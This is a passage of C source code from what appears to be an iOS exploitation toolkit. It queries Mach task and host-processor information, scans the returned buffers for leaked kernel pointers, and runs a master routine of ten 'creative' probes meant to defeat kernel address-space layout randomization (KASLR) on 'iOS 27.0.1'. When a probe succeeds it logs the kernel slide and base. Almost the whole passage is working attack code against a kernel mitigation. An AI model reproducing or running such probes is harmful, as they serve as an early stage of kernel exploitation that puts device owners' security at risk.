            CLOG(r, "  MACH_TASK_BASIC_INFO: vsize=%llu res=%llu",
                 (unsigned long long)basic.virtual_size,
                 (unsigned long long)basic.resident_size);
            scan_buffer(r, &basic, count * sizeof(natural_t), "mach_task_basic");
        }
    }

    // TASK_AUDIT_TOKEN — contains port namespace info
    {
        audit_token_t token;
        mach_msg_type_number_t count = TASK_AUDIT_TOKEN_COUNT;
        kern_return_t kr = task_info(mach_task_self(), TASK_AUDIT_TOKEN,
                                     (task_info_t)&token, &count);
        if (kr == KERN_SUCCESS) {
            CLOG(r, "  TASK_AUDIT_TOKEN: %u words", count);
            scan_buffer(r, &token, sizeof(token), "task_audit_token");
        }
    }

    // TASK_THREAD_TIMES_INFO
    {
        task_thread_times_info_data_t times;
        mach_msg_type_number_t count = TASK_THREAD_TIMES_INFO_COUNT;
        kern_return_t kr = task_info(mach_task_self(), TASK_THREAD_TIMES_INFO,
                                     (task_info_t)&times, &count);
        if (kr == KERN_SUCCESS) {
            scan_buffer(r, &times, count * sizeof(natural_t), "task_thread_times");
        }
    }

    // host_processor_info — may leak scheduler kernel pointers
    {
        natural_t ncpu;
        processor_info_array_t pinfo;
        mach_msg_type_number_t pinfo_count;
        kern_return_t kr = host_processor_info(mach_host_self(),
                                                PROCESSOR_CPU_LOAD_INFO,
                                                &ncpu, &pinfo, &pinfo_count);
        if (kr == KERN_SUCCESS) {
            CLOG(r, "  host_processor_info: %u cpus, %u words", ncpu, pinfo_count);
            scan_buffer(r, pinfo, pinfo_count * sizeof(natural_t), "host_cpu_load");
            vm_deallocate(mach_task_self(), (vm_address_t)pinfo,
                         pinfo_count * sizeof(natural_t));
        }
    }

    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Master Probe

bool kaslr_probe_creative(creative_kaslr_result_t *r) {
    memset(r, 0, sizeof(*r));

    CLOG(r, "╔═══════════════════════════════════════════╗");
    CLOG(r, "║  Creative KASLR Probes — iOS 27.0.1      ║");
    CLOG(r, "║  10 non-traditional techniques            ║");
    CLOG(r, "╚═══════════════════════════════════════════╝");

    typedef bool (*probe_fn)(creative_kaslr_result_t *);
    struct { probe_fn fn; const char *name; } probes[] = {
        { creative_probe_shared_region,  "shared_region_slide" },
        { creative_probe_thread_id_info, "thread_identifier_info" },
        { creative_probe_proc_pidinfo,   "proc_pidinfo" },
        { creative_probe_iosurface_port, "iosurface_mach_port" },
        { creative_probe_mach_exception, "mach_exception" },
        { creative_probe_kqueue,         "kqueue_kevent" },
        { creative_probe_vm_region,      "vm_region_recurse" },
        { creative_probe_port_context,   "port_context" },
        { creative_probe_sysctl,         "sysctl" },
        { creative_probe_log_state,      "task_info_extended" },
    };

    int count = sizeof(probes) / sizeof(probes[0]);
    for (int i = 0; i < count; i++) {
        __block bool hit = false;
        const char *pname = probes[i].name;
        probe_fn pfn = probes[i].fn;
        guard_result_t gr = guarded_run(pname, 3000, ^{
            hit = pfn(r);
            return hit;
        });
        if (gr.timed_out) {
            CLOG(r, "  → %s: TIMEOUT (3s)", pname);
            continue;
        } else if (gr.crashed) {
            CLOG(r, "  → %s: CAUGHT signal %d", pname, gr.signal_caught);
            continue;
        }
        CLOG(r, "  → %s: %s", pname, hit ? "*** HIT ***" : "miss");
        if (r->kaslr_defeated) {
            CLOG(r, "KASLR DEFEATED: slide=0x%llx base=0x%llx via probe %d (%s)",
                 (unsigned long long)r->kernel_slide,
                 (unsigned long long)r->kernel_base,
                 i + 1, probes[i].name);
            return true;
        }
    }

    CLOG(r, "═══════════════════════════════════════════");
    CLOG(r, "all %d creative probes completed — %d ran, %d had data, %d leaks found",
         count, r->probes_run, r->probes_with_data, r->leak_count);

    if (r->leak_count > 0) {
        CLOG(r, "candidate kernel pointers (not slide-aligned):");
        for (int i = 0; i < r->leak_count; i++) {
            CLOG(r, "  [%d] 0x%llx from %s (conf=%d)",
                 i, (unsigned long long)r->leaks[i].value,
                 r->leaks[i].source, r->leaks[i].confidence);
        }
    }

    if (r->shared_cache_slide_found) {
        CLOG(r, "shared_cache_slide=0x%llx (potential kernel slide correlator)",
             (unsigned long long)r->shared_cache_slide);
    }

    CLOG(r, "KASLR NOT DEFEATED — all creative probes exhausted");
    return false;
}
